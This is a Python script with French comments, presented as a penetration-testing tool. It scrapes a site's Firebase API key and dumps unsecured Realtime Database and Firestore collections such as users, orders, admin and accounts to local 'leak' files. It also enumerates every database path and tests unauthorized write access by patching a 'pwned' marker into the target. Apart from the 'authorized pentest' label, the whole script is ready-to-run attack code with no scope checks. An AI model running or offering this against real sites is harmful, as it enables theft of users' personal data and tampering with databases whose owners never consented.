
import requests
import json
import sys
import time
from urllib.parse import urlparse, parse_qs

#changez ces informations
TARGET_URL = "https://votresite.com"  
PROJECT_ID = "projet-12345"           
API_KEY = "AIzaSyDxxxxxxxxxxxxxxxx"   


print("🔥 FIREBASE FULL DB EXTRACTION - PENTEST MODE 🔥")
print(f"Target: {TARGET_URL} | Authorized Pentest")


if not PROJECT_ID or not API_KEY:
    print("[+] Auto-extract Firebase config...")
    js_content = requests.get(f"{TARGET_URL}/static/js/main.js").text
    import re
    config = re.search(r'apiKey["\']:\s*["\']([^"\']+)["\']', js_content)
    if config:
        API_KEY = config.group(1)
        print(f"API Key: {API_KEY[:20]}...")
    print("[!] Remplace manuellement PROJECT_ID/API_KEY si auto-fail")


RTDB_URL = f"https://{PROJECT_ID}-default-rtdb.firebaseio.com"
FIRESTORE_BASE = f"https://firestore.googleapis.com/v1/projects/{PROJECT_ID}/databases/(default)/documents"
headers = {'User-Agent': 'Mozilla/5.0 (compatible pentest)'}

def exploit_realtime():
    print("\n[EXPLOIT 1] REALTIME DB EXTRACTION")
    paths = ['/', '/users', '/data', '/admin', '/private', '/orders', '/profiles', '/posts']
    
    for path in paths:
        try:
            url = f"{RTDB_URL}{path}.json?print=pretty"
            r = requests.get(url, headers=headers, timeout=10)
            
            if r.status_code == 200:
                data = r.json()
                if data and data != {} and data != []:
                    print(f"\n✅ CRITICAL VULN: {path}")
                    print(json.dumps(data, indent=2)[:2000])
                    with open(f"leak_{path.replace('/','_')}.json", "w") as f:
                        json.dump(data, f, indent=2)
                    print(f"💾 Saved: leak_{path.replace('/','_')}.json")
                else:
                    print(f"ℹ️  {path}: Empty")
            else:
                print(f"❌ {path}: {r.status_code}")
        except Exception as e:
            print(f"❌ {path}: {e}")

def exploit_firestore():
    print("\n[EXPLOIT 2] FIRESTORE DOCUMENTS DUMP")
    collections = ['users', 'posts', 'orders', 'profiles', 'admin', 'accounts']
    
    for coll in collections:
        try:
            url = f"{FIRESTORE_BASE}/{coll}?key={API_KEY}"
            r = requests.get(url, headers=headers, timeout=10)
            
            if r.status_code == 200:
                data = r.json()
                if 'documents' in data and data['documents']:
                    print(f"\n✅ CRITICAL VULN: /{coll} ({len(data['documents'])} docs)")
                    for i, doc in enumerate(data['documents'][:10]):  
                        doc_id = doc['name'].split('/')[-1]
                        doc_data = {k: v['stringValue'] if 'stringValue' in v else v for k, v in doc.get('fields', {}).items()}
                        print(f"  📄 {doc_id}: {json.dumps(doc_data)}")
                    
                    
                    with open(f"firestore_{coll}.json", "w") as f:
                        json.dump(data, f, indent=2)
                    print(f"💾 Full dump: firestore_{coll}.json")
                else:
                    print(f"ℹ️  /{coll}: Empty")
            else:
                print(f"❌ /{coll}: HTTP {r.status_code}")
        except Exception as e:
            print(f"❌ /{coll}: {e}")

def shallow_enum():
    print("\n[EXPLOIT 3] SHALLOW ENUM (All Paths)")
    r = requests.get(f"{RTDB_URL}/.json?shallow=true", timeout=15)
    if r.status_code == 200:
        paths = r.json()
        print(f"📁 {len(paths)} paths trouvés: {list(paths.keys())}")
        for path in list(paths.keys())[:20]:  # Top 20
            full_data = requests.get(f"{RTDB_URL}/{path}.json").json()
            print(f"\n{path}: {json.dumps(full_data, indent=2)[:1000]}")
    else:
        print("❌ Shallow failed")

def write_test():
    print("\n[TEST 4] WRITE ACCESS (RCE potentiel)")
    test_data = {"pwned_by_pentester": "2026-04-20"}
    r = requests.patch(f"{RTDB_URL}/test.json", json=test_data)
    if r.status_code in [200]:
        print("🚨 MAX CRITICAL: WRITE ACCESS! Full compromise")
    else:
        print("✅ Write blocked (normal)")


if __name__ == "__main__":
    exploit_realtime()
    exploit_firestore()
    shallow_enum()
    write_test()
    
    print("\n🎯 PENTEST TERMINÉ")
    print("Fichiers leakés: ls *.json")
    print("Si VULN trouvées → Site compromis à 100%")